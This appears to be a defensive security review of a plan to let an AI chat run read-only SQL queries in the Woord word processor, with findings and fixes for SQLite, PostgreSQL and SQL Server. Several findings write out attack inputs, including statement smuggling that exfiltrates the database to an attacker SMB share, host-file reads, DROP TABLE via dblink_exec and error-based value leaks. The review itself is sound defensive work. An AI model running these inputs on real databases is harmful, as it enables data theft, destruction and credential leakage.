### Answers to Questions 1–7

1. **PostgreSQL (`NpgsqlBatchCommand` without parameters; `SET TRANSACTION READ ONLY` + `set_config`):**
   - **Splitting:** In Npgsql (`NpgsqlCommand.ProcessRawQuery`), an `NpgsqlBatchCommand` with `PlaceholderType.NoParameters` sets `FinalCommandText = CommandText` and bypasses `SqlQueryParser` — Npgsql does **not** split it on semicolons. It sends `FinalCommandText` in a single Extended Query Protocol `Parse` message, where PostgreSQL's `exec_parse_message` rejects multiple statements (`42601: cannot insert multiple commands into a prepared statement`), while allowing a single trailing `;`. Because the plan allows skipping live PostgreSQL tests when no container runs, Npgsql 10.0.4's exact parameterless wire path remains an **ASSUMPTION** until tested against a live server (see **F7**).
   - **Escaping `SET TRANSACTION READ ONLY`:** PostgreSQL's `check_transaction_read_only` (`variable.c`) forbids turning `transaction_read_only` off when `IsSubTransaction()`, `FirstSnapshotSet`, or `RecoveryInProgress()`. A `SELECT` pushes an active snapshot in `PortalRunSelect` before targetlist evaluation, so `SELECT set_config('transaction_read_only', 'off', true)` is expected to fail (`25001: transaction read-write mode must be set before any query`), and `WITH d AS (DELETE ... RETURNING *) SELECT * FROM d` fails (`25006`). However, `SET TRANSACTION READ ONLY` itself does **not** set `FirstSnapshotSet`; issuing a dummy `SELECT 1` right after `SET TRANSACTION READ ONLY` guarantees `FirstSnapshotSet = true` before the user query starts. Session-scoped `SELECT set_config('default_transaction_read_only', 'off', false)` (or `search_path`, `statement_timeout`) succeeds in a read-only transaction, though it does not unlock the current transaction and Npgsql resets session state on pool return (unless `No Reset On Close=true`). Side-effecting functions (`dblink_exec`, `pg_terminate_backend`, `lo_export`, `pg_advisory_lock`) remain possible if the DB role has privileges (**F7**, **F13**).

2. **SQL Server (ScriptDom):**
   - Single `SELECT` statements accepted by ScriptDom that still mutate state or read outside the database:
     - **Composable DML** (`SELECT * FROM (DELETE/UPDATE/INSERT/MERGE ... OUTPUT ...) AS x`) → `DataModificationTableReference` (fires triggers, advances `IDENTITY` permanently despite rollback, acquires X-locks).
     - **Sequences** (`SELECT NEXT VALUE FOR dbo.OrderSeq`) → `NextValueForExpression` (permanently increments sequence; **not** undone by `ROLLBACK`).
     - **Bulk file/UNC reads** (`SELECT * FROM OPENROWSET(BULK 'C:\file', SINGLE_BLOB) AS f`) → `BulkOpenRowset` (separate AST type from `OpenRowsetTableReference`).
     - **Ad-hoc / linked server / XML / cross-DB reads**: `OpenRowsetTableReference`, `OpenQueryTableReference`, `AdHocTableReference` (`OPENDATASOURCE`), `OpenXmlTableReference`, plus 4-part names (`[LinkedServer].[Db].[dbo].[Tbl]`) and 3-part names (`OtherDb.dbo.Tbl`) on `NamedTableReference` / `SchemaObjectFunctionTableReference` (`SchemaObject.ServerIdentifier != null`, `DatabaseIdentifier != null`), and host-reading TVFs like `sys.dm_os_file_exists` / `sys.fn_xe_file_target_read_file`.
   - **Is a visitor enough?** No. A visitor alone does not check `errors.Count == 0`, parser `initialQuotedIdentifiers: true` (matching `SqlClient`'s `QUOTED_IDENTIFIER ON`), single batch (`script.Batches.Count == 1`), single statement (`Statements.Count == 1 && Statements[0] is SelectStatement`), or `select.Into == null` (`Into` is a plain `SchemaObjectName`). Use top-level structural checks plus a `TSqlFragmentVisitor` (`Visit`, not unchained `ExplicitVisit`) that **allowlists** safe `TableReference` subtypes and blocks `NextValueForExpression`, `SelectSetVariable`, and remote `ServerIdentifier` (**F2**, **F13**).

3. **SQLite (`Mode=ReadOnly`, `ATTACH`, `PRAGMA`, WAL, extra connection-string settings):**
   - **`Mode=ReadOnly` is NOT enough** (plan claim at [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L32) is wrong): `Microsoft.Data.Sqlite`'s `SqliteDataReader.DisposeAsync()` automatically executes all remaining semicolon-separated statements in `CommandText`. After `SELECT 1; COMMIT;`, **`VACUUM INTO '<path>'` succeeds on a `SQLITE_OPEN_READONLY` connection** and writes a full copy of the database to any writable local path or remote UNC share (`\\attacker\share\db.sqlite`). `SELECT 1; COMMIT; ATTACH DATABASE ...` also runs on `DisposeAsync()` — while SQLite inherits `SQLITE_OPEN_READONLY` and rejects `?mode=rwc` escalation, it still opens arbitrary other local SQLite files or makes outbound SMB connections to `\\attacker\share\x.db`. Connection-level `PRAGMA`s also execute and persist on pooled connections (`Pooling=True` default) (**F1**).
   - **WAL:** Opening a WAL database with `Mode=ReadOnly` still creates `-shm` in writable folders, fails in read-only folders without pre-existing `-shm`, and fails with `SQLITE_READONLY_RECOVERY` if an uncheckpointed crash WAL needs recovery (**F8**).
   - **Connection strings with more settings:** Combining `Data Source=file:shop.db?mode=rwc` with `Mode=ReadOnly` fails to open (`SQLITE_PERM`: URI `mode` cannot be less restrictive than `SQLITE_OPEN_READONLY`); `Mode=Memory` breaks if forced to `ReadOnly`; and constructing a fresh `SqliteConnectionStringBuilder` (like [MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L133)) drops `Password`, `Cache`, `Default Timeout`, etc. (**F8**).

4. **First-word check:**
   - Wrongly refuses: parenthesised queries `(SELECT ...) UNION ALL (SELECT ...)`, idiomatic SQL Server `;WITH cte AS (...) SELECT ...`, nested block comments `/* outer /* inner */ still */ SELECT 1` (valid in PostgreSQL and SQL Server; conversely SQLite does *not* nest `/* */`, so a nesting stripper misparses SQLite), `SELECT*FROM t` / `SELECT(1)` (if whitespace-split), leading UTF-8 BOM `\uFEFF`, and PostgreSQL/SQLite `VALUES (...)` / PostgreSQL `TABLE t` (**F9**).

5. **Errors & `ChartNumbers.FromRecords`:**
   - **Listed error classes CAN hold record values:**
     - **SQLite error 1 (`SQLITE_ERROR`)**: `SELECT json_extract('{}', customer_name) FROM customers LIMIT 1` → `SQLite Error 1: 'bad JSON path: "Jansen"'` (and `group_concat` leaks whole tables).
     - **PostgreSQL SQLSTATE class 42**: `SELECT customer_name::regclass FROM customers LIMIT 1` → `42P01: relation "Jansen" does not exist` (likewise `::regtype`/`::regrole`/`::regnamespace` → `42704`, `::regprocedure` → `42601`/`42883`).
     - **SQL Server `102, 156, 207, 208, 209, 4104, 8120`**: all 7 are parse/bind-time errors for a single `SELECT` and cannot contain row values (still verify every `SqlError` in `SqlException.Errors`, not just `e.Number`).
     - In addition, [ChatPanel.cs](file:///C:/Projects/Woord/Woord/Ai/ChatPanel.cs#L36) sets `IncludeDetailedErrors = true`, so any uncaught exception from `list_tables` or `ask_data` goes verbatim to the provider (**F3**, **F4**).
   - **`ChartNumbers.FromRecords` and `report`:** `report` reveals exact per-column NULL/empty counts (`"{empty} rows have no {col}"`), skipped-row counts, and value-format ambiguity (`"can be read in two ways"` for `1.234`); `ChartException` reveals count of non-numeric cells, whether any value is `< 0`, or whether all values are `0`/NULL. None of these may go to the chat (**F10**).

6. **Answer types (`decimal`, `date`, `NULL`, duplicate/empty column names) & `calculation = "none"`:**
   - **`decimal`:** Works in both table (right-aligned via `IsNumbers`, formatted with current culture) and chart (`Convert.ToDouble` for Y, `G29` for X labels). (PostgreSQL `numeric` > 29 digits / `NaN` still throws in `NpgsqlDataReader.GetValues`, existing `MergeSource` behavior.)
   - **`date`:** `MergeSource.Printable` converts `DateOnly`/`DateTimeOffset`/UTC `DateTime` to local `DateTime`; `DateFormat` picks `"d"`/`"g"`/`"G"` cleanly in table and chart X-axis. SQLite dates arrive as `string` and sort by `Year()` + `DateTime.TryParse` in `LabelsOf`.
   - **`NULL`:** `DBNull.Value` becomes `""` in tables, empty cells in chart series, `"-"` as a chart group label, and skipped rows on scatter X-axis. For 0 rows, `ChartNumbers.Check` refuses, while `InsertTable` currently inserts a header-only table unless blocked in `QueryForm` (**F11**).
   - **Duplicate / empty column names:** `MergeSource.AddColumn` ([MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L189-L195)) turns empty names into `Column1`, `Column2`, ... and deduplicates case-insensitively (`Name`, `Name2`). However, `InsertTable` misses `MaxTableColumns = 63` ([Form1.Data.cs](file:///C:/Projects/Woord/Woord/Form1.Data.cs#L14)) and ignores `after`/`at_end` (**F11**).
   - **`calculation = "none"` for groups:** Does **not** group (`ChartNumbers.cs:77`). If column 0 has duplicate labels (model omitted `GROUP BY`, returned long-format `month, product, sales`, or `LabelsOf` collapsed `NULL`/`""`/`"-"` or `"North"`/`"North "` or `10.0`/`10.00`), it silently draws duplicate bars/slices with identical labels — a wrong chart that looks right (**F5**).

7. **The tools (modal window, Stop, closing Woord, source changed in another window):**
   - **Modal window & Stop:** While `QueryForm` or the `list_tables` consent prompt is open via `ShowDialog(this)`, `Form1` (including `ChatPanel`'s `Stop` button) is disabled. If the `list_tables` consent prompt uses `XtraMessageBox.Show` (or lacks `CloseWhen(cancellation)` like [ApprovalForm.cs](file:///C:/Projects/Woord/Woord/Ai/ApprovalForm.cs#L93-L97)), external `Stop` / `UseData` / `DocumentLoaded` / shutdown cannot close it (**F12**).
   - **UI freeze & SQLite cancellation:** `TablesAsync` ([MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L141-L151)) does not use `Task.Run` and opens SQLite without `Mode=ReadOnly`; calling it inside `OnUiThread` freezes the UI thread on SQLite and can create an empty `.db` file if `Mode=ReadWriteCreate`. Mid-query SQLite `ExecuteReaderAsync` ignores `CancellationToken` on CPU-bound queries unless `sqlite3_interrupt` is registered (**F12**).
   - **Closing Woord:** `ConfirmClose()` calls `chat?.Stop()`, which closes modal forms wired with `CloseWhen(cancellation)`. `QueryForm` must cancel its in-flight DB query in `OnFormClosed`, ignore stale completions (`running != cancellation`), validate table/chart fit *inside* `QueryForm` before closing, and `ask_data` must check `editor.IsDisposed` / `ReadOnly` / `Place` both before and after `ShowDialog` (as [DocumentTools.Images.cs](file:///C:/Projects/Woord/Woord/Ai/DocumentTools.Images.cs#L26-L35) does).
   - **Source changed in another window:** `Form1` caches `settings` in memory. Without `ReloadSettings(tell: false)`, `list_tables`/`ask_data` use stale definitions; if session consent is keyed by `source.Name` instead of `(Kind, ConnectionString)`, editing `"Shop"` in another window to point to another DB leaks the new DB's schema without asking (**F6**).

---

### Findings

#### F1 — BLOCKING — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L32), [MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L132-L133), [MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L163-L175)
- **Concrete input:**
  - `SELECT 1; COMMIT; VACUUM INTO 'C:\Users\victim\copy.db'` (or `'\\attacker\share\stolen.db'`) — passes the `SELECT` prefix check; `SqliteDataReader.DisposeAsync()` runs the trailing `COMMIT` and `VACUUM INTO`, which SQLite explicitly allows on `SQLITE_OPEN_READONLY`, writing/exfiltrating the full database file.
  - `SELECT 1; COMMIT; ATTACH DATABASE '\\attacker\share\x.db' AS x` — runs on `DisposeAsync()`, triggering outbound SMB (NTLM leak) or attaching another local SQLite file.
  - `SELECT 1; PRAGMA busy_timeout = 0` — executes and persists on the pooled SQLite connection (`Pooling=True` default).
- **Fix:** For SQLite `readOnly`: set `Pooling = false`; on `connection.Handle` via `SQLitePCL.raw`, install `sqlite3_set_authorizer` allowing only `SQLITE_SELECT`, `SQLITE_READ`, `SQLITE_FUNCTION`, `SQLITE_RECURSIVE` (blocks `ATTACH`, `DETACH`, `PRAGMA`, `TRANSACTION`, `VACUUM INTO`, and all writes at prepare time), call `sqlite3_limit(..., SQLITE_LIMIT_ATTACHED, 0)`, and prepare with `sqlite3_prepare_v2` verifying no second statement exists in `pzTail` and `sqlite3_stmt_readonly(stmt) != 0`.

#### F2 — BLOCKING — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L34)
- **Concrete input:**
  - `SELECT * FROM (DELETE FROM Orders OUTPUT DELETED.*) AS x` (`DataModificationTableReference` — fires triggers, advances `IDENTITY` permanently despite rollback).
  - `SELECT NEXT VALUE FOR dbo.InvoiceSeq` (`NextValueForExpression` — permanently increments sequence; not rolled back).
  - `SELECT * FROM OPENROWSET(BULK 'C:\Windows\win.ini', SINGLE_BLOB) AS f` (`BulkOpenRowset` — distinct node from `OpenRowsetTableReference`; reads host files or leaks NTLM via UNC path).
  - `SELECT * FROM [LinkedServer].[OtherDb].[dbo].[Secrets]` (`NamedTableReference` with `SchemaObject.ServerIdentifier != null` — reads outside the database without `OPENQUERY`/`OPENROWSET`/`OPENDATASOURCE`).
- **Fix:** Parse with `new TSql170Parser(initialQuotedIdentifiers: true)`. Require `errors.Count == 0`, `script.Batches.Count == 1`, `batch.Statements.Count == 1`, `batch.Statements[0] is SelectStatement select`, `select.Into == null`. Walk with a `TSqlFragmentVisitor` (overriding `Visit`, not unchained `ExplicitVisit`) that **allowlists** safe `TableReference` types (`NamedTableReference`, `QueryDerivedTable`, `JoinTableReference`, `JoinParenthesisTableReference`, `PivotedTableReference`, `UnpivotedTableReference`, `InlineDerivedTable`, `OpenJsonTableReference`, `SchemaObjectFunctionTableReference`) and rejects `NextValueForExpression`, `SelectSetVariable`, and any `SchemaObjectName` with `ServerIdentifier != null` (and `DatabaseIdentifier != null` to prevent cross-DB reads).

#### F3 — BLOCKING — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L19-L22)
- **Concrete input:**
  - SQLite: `SELECT json_extract('{}', customer_name) FROM customers LIMIT 1` → `SqliteErrorCode == 1` (`'bad JSON path: "Jansen"'`).
  - PostgreSQL: `SELECT customer_name::regclass FROM customers LIMIT 1` → `SqlState == "42P01"` (`relation "Jansen" does not exist`); `::regtype` / `::regrole` / `::regnamespace` → `42704`; `::regprocedure` → `42601`/`42883`.
  - Both pass the plan's error-code allowlist and send record values to the provider when the user presses *Let the chat correct it*.
- **Fix:** Only permit sending an error back to the chat if it occurs at **prepare/compile time** (before any row is read): in SQLite, prepare with `sqlite3_prepare_v2` before stepping; in PostgreSQL, run `PrepareAsync()` (`Parse`/`Describe`) before `ExecuteReaderAsync()`; in SQL Server, verify **every** `SqlError` in `SqlException.Errors` is in `{102, 156, 207, 208, 209, 4104, 8120}`. Execution-time errors must never leave `QueryForm`.

#### F4 — BLOCKING — VERIFIED
- **Location:** [ChatPanel.cs](file:///C:/Projects/Woord/Woord/Ai/ChatPanel.cs#L36), [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L10-L22)
- **Concrete input:** Any unhandled exception thrown inside `list_tables` or `ask_data` (`SqlException`, `PostgresException`, `SqliteException`, `ChartException`, DevExpress exception) is forwarded verbatim to the model provider by `FunctionInvokingChatClient` because `IncludeDetailedErrors = true`.
- **Fix:** Wrap both `list_tables` and `ask_data` in `try { ... } catch (Exception e) when (e is not OperationCanceledException)` returning a fixed generic error string (matching [DocumentTools.Charts.cs](file:///C:/Projects/Woord/Woord/Ai/DocumentTools.Charts.cs#L105-L110) and [DocumentTools.Images.cs](file:///C:/Projects/Woord/Woord/Ai/DocumentTools.Images.cs#L39)).

#### F5 — BLOCKING — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L17), [ChartNumbers.cs](file:///C:/Projects/Woord/Woord/Ai/ChartNumbers.cs#L77-L80), [ChartNumbers.cs](file:///C:/Projects/Woord/Woord/Ai/ChartNumbers.cs#L170-L176)
- **Concrete input:**
  - `SELECT Region, Amount FROM Orders` (≤ 50 rows, missing `GROUP BY`) or `SELECT Month, Product, Sales FROM Summary` → `calculation = "none"` creates one bar/slice per row with repeated labels (`North`, `North`, `South`, `North`).
  - `SELECT Region, SUM(Amount) FROM Orders GROUP BY Region` where `Region` contains `NULL` and `""` (both become `"-"`), or `"North"` and `"North "` (trimmed to `"North"`), or `10.0` and `10.00` (formatted to `"10"`) → duplicate bars/slices for the same label.
- **Fix:** For non-scatter charts in `ask_data`, check formatted column-0 labels for duplicates after `ChartNumbers.FromRecords`; if duplicates exist, refuse inside `QueryForm` with a clear message telling the user to group by the first column (`GROUP BY`) rather than silently inserting a broken chart.

#### F6 — BLOCKING — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L12), [Form1.Ai.cs](file:///C:/Projects/Woord/Woord/Form1.Ai.cs#L88-L99), [McpConnections.cs](file:///C:/Projects/Woord/Woord/Ai/McpConnections.cs#L67)
- **Concrete input:** User approves `list_tables` for `"Shop"` (`TestShop.db`). In a second Woord window, `"Shop"` is edited to point to `ProdPayroll.db` (same name, different `ConnectionString` or `Kind`). The chat calls `list_tables("Shop")` or `ask_data("Shop", ...)` again: keying session approval by `source.Name` sends `ProdPayroll.db`'s schema to the provider without asking; omitting `ReloadSettings(tell: false)` queries the stale connection or misses deletions/edits.
- **Fix:** Call `ReloadSettings(tell: false)` at the start of `list_tables` and `ask_data`. Key session approval by `(source.Kind, source.ConnectionString)` (not `source.Name`, as `McpConnections` does). Snapshot the `MergeSource` when `QueryForm` opens, display both name and database kind, and check on `Run` whether the source on disk changed since `QueryForm` opened.

#### F7 — SHOULD-FIX — ASSUMPTION
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L33), [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L45)
- **Concrete input:** `BEGIN; SET TRANSACTION READ ONLY;` followed directly by `SELECT set_config('transaction_read_only', 'off', true)` (relying on table-less `SELECT` pushing a snapshot before evaluating `set_config`), or `SELECT 1; COMMIT; DROP TABLE t` in a single parameterless `NpgsqlBatchCommand` on Npgsql 10.0.4 (untested if container tests are skipped), or `SELECT set_config('default_transaction_read_only', 'off', false)` when `No Reset On Close=true`.
- **Fix:** Issue `SET TRANSACTION READ ONLY` and `SELECT 1` before the user's `NpgsqlBatchCommand` so `FirstSnapshotSet = true` is guaranteed before the user query starts, and make real PostgreSQL tests required for verifying Npgsql 10.0.4's parameterless `NpgsqlBatchCommand` rejection.

#### F8 — SHOULD-FIX — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L32), [MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L132-L133)
- **Concrete input:**
  - `ConnectionString` = `Data Source=file:shop.db?mode=rwc` + forced `Mode=ReadOnly` → fails to open (`SQLITE_PERM`).
  - `ConnectionString` = `Data Source=shop.db;Password=secret;Default Timeout=5` → building a new `SqliteConnectionStringBuilder` (as [MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L133) does for paths) strips `Password` and `Default Timeout`.
  - WAL-mode SQLite DB in a read-only folder (no `-shm`) or with unrecovered `-wal` → fails to open under `Mode=ReadOnly` (and in writable folders still creates `-shm`).
- **Fix:** Mutate `new SqliteConnectionStringBuilder(ConnectionString)` (preserving `Password`, `Cache`, `Default Timeout`), normalize `?mode=rw`/`?mode=rwc` in `file:` URIs to `mode=ro` (reject `Mode=Memory` or handle explicitly), set `Mode = SqliteOpenMode.ReadOnly` and `Pooling = false`, and surface WAL read-only-folder/recovery errors cleanly in `QueryForm`.

#### F9 — SHOULD-FIX — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L31)
- **Concrete input:** `(SELECT region, total FROM o2025) UNION ALL (SELECT region, total FROM o2026)`, SQL Server `;WITH cte AS (...) SELECT * FROM cte`, PostgreSQL/SQL Server nested block comment `/* a /* b */ c */ SELECT 1`, `SELECT*FROM orders`, or leading `\uFEFFSELECT 1`.
- **Fix:** For SQL Server, remove the first-word check and let ScriptDom validate the whole query. For PostgreSQL and SQLite, skip whitespace/BOM and dialect-accurate comments (nested `/* */` for PostgreSQL, non-nested for SQLite), allow leading `(` (and `VALUES`/`TABLE` where supported), and match keyword boundaries rather than space-separated words.

#### F10 — SHOULD-FIX — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L17-L20), [ChartNumbers.cs](file:///C:/Projects/Woord/Woord/Ai/ChartNumbers.cs#L97-L115), [DocumentTools.Charts.cs](file:///C:/Projects/Woord/Woord/Ai/DocumentTools.Charts.cs#L54)
- **Concrete input:** `SELECT region, CASE WHEN substr(secret,1,1)='A' THEN NULL ELSE 1 END AS v FROM t` — if `ask_data` reuses `InsertDataChart`'s `$"Inserted as chart {n}: {report}"`, `report` leaks per-column NULL counts (`"3 rows have no v"`) and ambiguous-number format notes to the provider.
- **Fix:** Keep `ChartNumbers.FromRecords`'s `report` and any `ChartException` strictly inside `QueryForm`; return only row count and column names to the chat.

#### F11 — SHOULD-FIX — VERIFIED
- **Location:** [DocumentTools.Table.cs](file:///C:/Projects/Woord/Woord/Ai/DocumentTools.Table.cs#L14-L31), [Form1.Data.cs](file:///C:/Projects/Woord/Woord/Form1.Data.cs#L14), [Form1.Data.cs](file:///C:/Projects/Woord/Woord/Form1.Data.cs#L123), [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L15-L18)
- **Concrete input:**
  - `ask_data(..., output: "table", at_end: true)` while the cursor is in a header/footer or multiple table cells are selected → `InsertTable` ignores `after`/`at_end` and checks `CanExecute(InsertTable)` at the caret.
  - `SELECT * FROM wide_table` (> 63 columns) → `InsertTable` has no 63-column guard (only `Form1.Data.cs:123` does), creating a table Word cannot open.
  - Query returning 0 rows → `InsertTable` inserts a header-only table.
- **Fix:** Support `after`/`at_end` in `InsertTable` via `Place(after, at_end, "a table", ...)` plus `!editor.Document.IsDocumentProtected` (checking `Place` before opening `QueryForm` and again before inserting, matching [DocumentTools.Images.cs](file:///C:/Projects/Woord/Woord/Ai/DocumentTools.Images.cs#L26-L35)). Validate `rows.Count > 0`, `columns.Count <= 63` (table), and `ChartNumbers.FromRecords` + `Check(kind)` (chart) **inside `QueryForm`** before closing so errors keep `QueryForm` open.

#### F12 — SHOULD-FIX — VERIFIED
- **Location:** [MergeSource.cs](file:///C:/Projects/Woord/Woord/MailMerge/MergeSource.cs#L141-L151), [DocumentTools.cs](file:///C:/Projects/Woord/Woord/Ai/DocumentTools.cs#L436-L444), [ApprovalForm.cs](file:///C:/Projects/Woord/Woord/Ai/ApprovalForm.cs#L93-L97), [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L10-L18)
- **Concrete input:**
  - `list_tables` wrapped in `OnUiThread` calling `TablesAsync` directly on a SQLite file on a slow/locked share → `Microsoft.Data.Sqlite` runs synchronously and freezes the UI thread (and if `ConnectionString` has `Mode=ReadWriteCreate` for a missing path, `Connect()` creates an empty `.db` file).
  - `list_tables` consent prompt shown via `XtraMessageBox.Show` → `Stop` / `Form1` close cannot dismiss it.
  - Slow/infinite SQLite query (`WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r) SELECT count(*) FROM r`) in `QueryForm` → `CancellationToken` does not interrupt stepping, leaving the worker thread stuck after Stop/Close (exact `Microsoft.Data.Sqlite` 10.0.16 stepping interruption is an **ASSUMPTION** until tested).
- **Fix:** Execute `list_tables` DB I/O off the UI thread (`Task.Run`) using the read-only connection, marshalling only the consent dialog to the UI thread; use a custom `XtraForm` with `CloseWhen(cancellation)` (like [ImageForm.cs](file:///C:/Projects/Woord/Woord/Ai/ImageForm.cs#L178-L183)) for both the consent prompt and `QueryForm`; register `cancellation.Register(() => SQLitePCL.raw.sqlite3_interrupt(connection.Handle))` for SQLite queries; execute `QueryForm`'s visible `Unmasked` text box content rather than the raw model string.

#### F13 — ACCEPTED-RISK — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L36-L37)
- **Concrete input:** PostgreSQL `SELECT dblink_exec('dbname=shop', 'DROP TABLE orders')`, `SELECT pg_terminate_backend(pid) FROM pg_stat_activity`, `SELECT lo_export(...)`; SQL Server `SELECT * FROM sys.dm_os_file_exists('\\attacker\share\x')` or `sys.fn_xe_file_target_read_file(...)` or side-effecting CLR/UDFs.
- **Fix:** Already accepted by the plan (user reads SQL before *Run*, least-privilege DB login prevents it; extend the warning to mention SQL Server built-in/user functions too).

#### F14 — ACCEPTED-RISK — VERIFIED
- **Location:** [2026-12-28-ask-your-data.md](file:///C:/Projects/Woord/docs/plans/2026-12-28-ask-your-data.md#L19)
- **Concrete input:** `SELECT 1 FROM users WHERE name = 'Admin' AND password LIKE 'S%'` — if the user overlooks the predicate and presses both *Run* and *Insert*, the returned row count (`1` vs `0`) leaks 1 bit to the provider.
- **Fix:** Mitigated by user review of visible SQL before *Run* and manual *Insert*; keep as accepted risk per user decision.

---

### 8. Assumptions the Plan Depends On

1. **Npgsql 10.0.4 sends a single parameterless `NpgsqlBatchCommand` without splitting on semicolons, and PostgreSQL rejects two statements while accepting a trailing `;` and `;` in string literals.**
   - *Proving test:* Integration test against real PostgreSQL with `Npgsql` 10.0.4 running `SELECT 1; COMMIT; DROP TABLE t`, `SELECT 1;`, and `SELECT ';'` in one parameterless `NpgsqlBatchCommand`. (Plan L45 makes this optional when no container is available.)
2. **PostgreSQL `SET TRANSACTION READ ONLY` cannot be undone by `SELECT set_config('transaction_read_only', 'off', true)` as the first query after `SET TRANSACTION READ ONLY`.**
   - *Proving test:* Integration test against a writable (primary) PostgreSQL server running `BEGIN; SET TRANSACTION READ ONLY;` then `SELECT set_config('transaction_read_only', 'off', true)` (plus `WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d`) and asserting failure + unchanged table. **None exists in the plan** for `set_config`.
3. **SQLite `Mode=ReadOnly` blocks writes via `ATTACH`, `VACUUM INTO`, and `PRAGMA`, and works on WAL databases and URI/extra-setting connection strings.**
   - *Proving test:* Real SQLite tests (no container needed) for `SELECT 1; COMMIT; VACUUM INTO '<tmp>'` (**currently disproved — F1**), `SELECT 1; COMMIT; ATTACH DATABASE '<tmp>' AS x`, `SELECT 1; PRAGMA ...` across pooled connections, a WAL database (writable folder, read-only folder, unrecovered WAL), and `Data Source=file:<path>?mode=rwc;Cache=Shared`. Plan L44 only covers `ReadWriteCreate` and `ATTACH`.
4. **ScriptDom (`TSql170Parser`, `initialQuotedIdentifiers: true`) rejects all mutating/out-of-DB single-`SELECT` forms and matches `Microsoft.Data.SqlClient` 7.1.2 parsing.**
   - *Proving test:* ScriptDom unit tests for `DataModificationTableReference`, `NextValueForExpression`, `BulkOpenRowset`, `OpenRowsetTableReference`, `OpenQueryTableReference`, `AdHocTableReference`, `OpenXmlTableReference`, 4-part/3-part names, `SELECT INTO`, `GO` batches, `;WITH`, and `(SELECT ...)`; plus a real SQL Server test verifying `QUOTED_IDENTIFIER` parity. **None exists in the plan** for composable DML, `NEXT VALUE FOR`, `OPENROWSET(BULK ...)`, or 4-part names.
5. **Listed error classes (SQLite error 1, PostgreSQL class 42, SQL Server 102/156/207/208/209/4104/8120) never include record values.**
   - *Proving test:* Real SQLite test running `SELECT json_extract('{}', name) FROM t` and real PostgreSQL test running `SELECT name::regclass FROM t` asserting neither error is offered to the chat (**currently disproved without prepare-time separation — F3**). **None exists in the plan** for value leaks inside the allowlisted error codes.
6. **`CancellationToken` interrupts a slow/infinite SQLite query when the user clicks Stop or closes `QueryForm`.**
   - *Proving test:* Real SQLite test running `WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r) SELECT count(*) FROM r`, cancelling after 100 ms, and asserting termination within 1 s. **None exists in the plan.**
7. **Cross-window `settings.json` changes and closing `Form1` during an active `list_tables` / `QueryForm` tool call neither leak schema nor hang.**
   - *Proving test:* Unit tests that (a) overwrite `settings.json` with a different `ConnectionString` under the same source name between `list_tables` calls and assert a new consent prompt is shown, (b) cancel the chat token while the `list_tables` consent form and `QueryForm` are open and assert both close cleanly, and (c) run `ask_data` with `output: "table"`, `at_end: true`, >63 columns, 0 rows, and duplicate chart labels. **None exists in the plan.**

BLOCKING: 6, SHOULD-FIX: 6, ACCEPTED-RISK: 2
